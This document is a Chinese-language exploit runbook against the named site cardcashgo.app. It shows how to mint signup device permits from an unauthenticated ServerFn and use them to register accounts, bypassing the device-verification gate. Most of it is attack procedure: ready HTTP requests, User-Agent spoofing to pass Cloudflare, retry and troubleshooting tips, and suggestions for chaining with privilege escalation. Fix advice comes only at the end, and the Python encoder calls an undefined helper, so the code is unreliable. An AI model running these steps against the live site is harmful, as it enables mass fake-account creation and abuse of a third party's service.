# cardcashgo.app 注册 device-verification 门禁：公开未鉴权 ServerFn 自签 devicePermit

## 一、适用面与原理

一类 TanStack Start / SolidStart 前端会把「业务 ServerFn」编译成公开 RPC：

```
POST /_serverFn/<64-hex hash>
x-tsr-serverFn: true
Content-Type: application/json
body = seroval 编码（不是裸 JSON）
```

注册流程被拆成两步：

1. 前端先调 `identity.functions` 里的 device-permit handler，拿一次性 `devicePermit`；
2. 再调 Supabase GoTrue `/auth/v1/signup`，把 permit 放进 `data.signup_device_permit` 由服务端校验。

**缺陷点**：第 1 步的 handler 只有 `t({method:'POST'})` 而没有 `.middleware([...])`（同一份 chunk 里其余 6 个 handler 全部带 middleware），
即不校验登录态、不校验设备指纹、不校验任何 proof-of-work —— 任何匿名者都能领到合法 permit，且每次调用返回一个全新 UUID。

门在「逻辑上」仍在（无 permit 的 signup 一定被拒），但**许可的签发端完全开放**，等价于门禁失效。

## 二、前置条件

1. **anon key**：从主站前端 bundle 现取 Supabase 项目地址 + publishable/anon JWT（`role:anon`）。随构建轮换，勿抄死值。
   ```bash
   curl -sk https://<FRONTEND_HOST>/ | grep -oE 'assets/[^"]+\.js' | head -5
   curl -sk https://<FRONTEND_HOST>/.well-known/oauth-protected-resource   # authorization_servers 直接给 <ref>.supabase.co/auth/v1
   ```
2. **ServerFn hash**：从 `assets/identity.functions-*.js` 取 64 位 hex。定位特征：
   ```js
   s = t({ method: `POST` }).handler(e(`<64-hex>`));     // 无 middleware —— 就是它
   // 同文件其余 6 个均形如 t({method:`POST`}).middleware([n]).handler(...)
   ```
3. **请求头三件套缺一不可**：`x-tsr-serverFn: true`、`Origin` 与 `Referer` 均为 `https://<FRONTEND_HOST>`、**桌面浏览器 UA**。
   缺 UA 会被 Cloudflare 直接回 `403 error 1010`（最常见的假阴性）。
4. 执行机必须 `curl --noproxy '*'` 直连（或 python `urllib` 用 `ProxyHandler({})` / requests `trust_env=False`）。走平台代理会改写响应。

## 三、步骤 0：阴性基线（证明门禁真实存在）

```http
POST /auth/v1/signup HTTP/2
Host: <ref>.supabase.co
apikey: <ANON>
Authorization: Bearer <ANON>
Content-Type: application/json

{"email":"probe001@example.com","password":"Str0ngPass2026zz"}
```

期望回显：

```
HTTP 500
{"code":"23514","message":"Device verification required. Create your account on CardCashGo."}
```

判据：**不带 permit 的注册一律被 23514 拦**。phone 通道 `POST /auth/v1/otp` 同响应，说明全注册面共用这道门。
若这一步直接建号成功，说明门禁已撤，本条不适用。

## 四、步骤 1【核心】匿名领取 devicePermit

```http
POST /_serverFn/<HASH> HTTP/2
Host: www.cardcashgo.app
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
x-tsr-serverFn: true
Origin: https://www.cardcashgo.app
Referer: https://www.cardcashgo.app/
Content-Type: application/json

（seroval）{"t":10,"i":0,"p":{"k":["data"],"v":[{"t":10,"i":1,"p":{"k":["email","phone","first_name","last_name","referral_code"],"v":[{"t":1,"s":"probe003@example.com"},{"t":1,"s":"+1 202-555-0123"},{"t":1,"s":"Alex"},{"t":1,"s":"Moreno"},{"t":1,"s":""}]},"o":0}]},"o":0},"f":127,"m":[]}
```

**注意：不要带 `Authorization` 头**（整字段删除，不要填假值）——这是判据的一部分。

期望回显：

```
HTTP 200
{"result":{"ok":true,"devicePermit":"f4b74146-7737-464a-879b-03243544b0c8"},"error":"<UNDEFINED>"}
```

判据：匿名拿到 `ok:true` + 一个全新 UUID，且签发端没有要求任何设备证明/签名/验证码 ⇒ **permit 可自签**。

seroval 编码最小实现（`encode_payload` 把 `{"data":{...}}` 编成上形）：

```python
def encode_payload(d):
    def val(x):
        if isinstance(x, str):  return {"t": 1, "s": x}
        if isinstance(x, bool): return {"t": 2, "s": 1 if x else 0}
        if isinstance(x, dict):
            return {"t": 10, "i": 1, "p": {"k": list(x.keys()), "v": [val(v) for v in x.values()]}, "o": 0}
        raise TypeError(x)
    return '{"t":10,"i":0,"p":{"k":["data"],"v":[%s]},"o":0},"f":127,"m":[]}' % _seroval_wrap(d)
```

## 五、步骤 2：带自签 permit 建号

```http
POST /auth/v1/signup HTTP/2
Host: <ref>.supabase.co
apikey: <ANON>
Content-Type: application/json

{"email":"probe003@example.com","password":"Str0ngPass2026zz",
 "data":{"first_name":"Alex","last_name":"Moreno","signup_device_permit":"f4b74146-7737-464a-879b-03243544b0c8"}}
```

期望回显：

```
HTTP 200
{"id":"3d6f2beb-9831-45a6-ac7c-e163bd10881b","role":"authenticated",
 "email":"probe003@example.com","confirmation_sent_at":"2026-11-10T20:02:27.284532867Z",
 "user_metadata":{"signup_device_permit":"f4b74146-..."}}
```

判据：返回 `id` + `confirmation_sent_at`（不再是 23514）⇒ 门禁被完整绕过，账号真实落库。

## 六、步骤 3：permit 复用边界（一票一号，但可无限铸造）

```
同 permit + 换邮箱 → HTTP 500 {"code":"23514","message":"Device verification expired. Please try again."}
新 permit + 换邮箱 → 同上（permit 与 email 强绑定）
```

即 permit 是「一次性、绑定邮箱」的，但**签发端每次调用都发新 UUID 且无限速（约 8 次调用无 429）**，
所以对批量造号没有任何约束力。

## 七、危害上限（必须如实写出，别夸大）

1. `GET /auth/v1/settings` 实测 `mailer_autoconfirm: false` ⇒ **必须真实收信点确认链接**才能换 session。
   未确认账号走 password grant：`HTTP 400 {"error_code":"email_not_confirmed","msg":"Email not confirmed"}`。
2. 注册用一次性邮箱域名黑名单由服务端强制（60+ 域名）：`*@mail.tm` 在步骤 1 就返回
   `{"ok":false,"error":"Temporary or disposable email addresses aren't accepted."}`。
3. 因此本漏洞单独**不产出可用会话**；要闭合「拿到账号」还需一个能真实收信的自有域名/邮箱。
   定级 low 的依据就在这里。

## 八、复测注意（2026-11-10 追加重测）

- 不带 permit 的 signup 仍稳定 `23514`（门禁还在）。
- 同 hash 的 permit 签发端仍可**匿名到达**（HTTP 200 业务响应，不是 Forbidden / Unauthorized），
  但当天返回：`{"ok":false,"error":"Signup is unavailable right now. Please try again later."}`
  —— 这是**业务级总开关**（站点主动暂停注册），不是鉴权修复。
- 所以复用顺序改成：**先打步骤 0 看 23514 是否还在 → 再打步骤 1 看是 ok:true 还是 "Signup is unavailable"**。
  出现后者说明当前时段站点关闭了注册，换时段再试，不要误判成漏洞失效。

## 九、失败时的常见原因

| 现象 | 原因 |
|---|---|
| `404` / `Server action not found` | ServerFn hash 随构建轮换，重新从 `assets/identity.functions-*.js` 取 |
| `400` zod `expected string` / `path:["email"]` | body 不是 seroval 形态，或漏了 `Content-Type: application/json` |
| `403 error 1010` | 缺桌面浏览器 UA（Cloudflare UA 指纹拦截），最常见假阴性 |
| `403` HTML 页面 | 缺 `x-tsr-serverFn: true`，或 `Origin`/`Referer` 不同源 |
| `Unauthorized: Invalid token` | 误带了失效/伪造的 Authorization 头；本 handler 应**不带**该头 |
| `200 {"ok":false,"error":"Signup is unavailable right now..."}` | 站点注册总开关关闭（业务态），不是漏洞修复 |
| `200 {"ok":false,"error":"Temporary or disposable email addresses aren't accepted."}` | 邮箱域名在黑名单，换自有域名 |
| `500` 23514 `Device verification expired` | permit 与 email 不匹配（一票一号），需为新邮箱重新领 |

## 十、修复建议

1. 给该 handler 补上设备/来源校验：至少要求已签发的短期挑战（nonce + 时间窗 + 一次性消费），或复用与 signup 同一套中间件；
2. permit 不能只靠「随机 UUID」当凭证——UUID 可被任何能调接口的人铸造，必须绑定服务端可验证的 proof（Turnstile/hCaptcha token、设备指纹签名、IP+UA 指纹）；
3. 在网关层对 `/_serverFn/*` 做统一鉴权清单，逐个 handler 显式声明 `middleware([])`，避免「漏挂」；
4. 注册总开关与 permit 签发端共用同一开关，避免出现「注册关了但签发端还开着」的状态差。

## 十一、与同目标其它条目的关系

- `cardcashgo-serverfn-supervisor-mail-hook-missing-role-guard`：另一条 ServerFn 缺角色门，属**已登录后的权限提升**，本条是**未登录即可铸造凭证**，两者不重复。
- `cardcashgo-serverfn-confirm-payment-escrow-funding-gate-miss` / `supabase-p2p-mark-paid-escrow-gate-missing`：业务前置校验缺失，与本条无关。
- `supabase-gotrue-auth-v1-factors-...`：拿到 session 之后自签 aal2 的链路，可与本条组合（先有号、再提权）。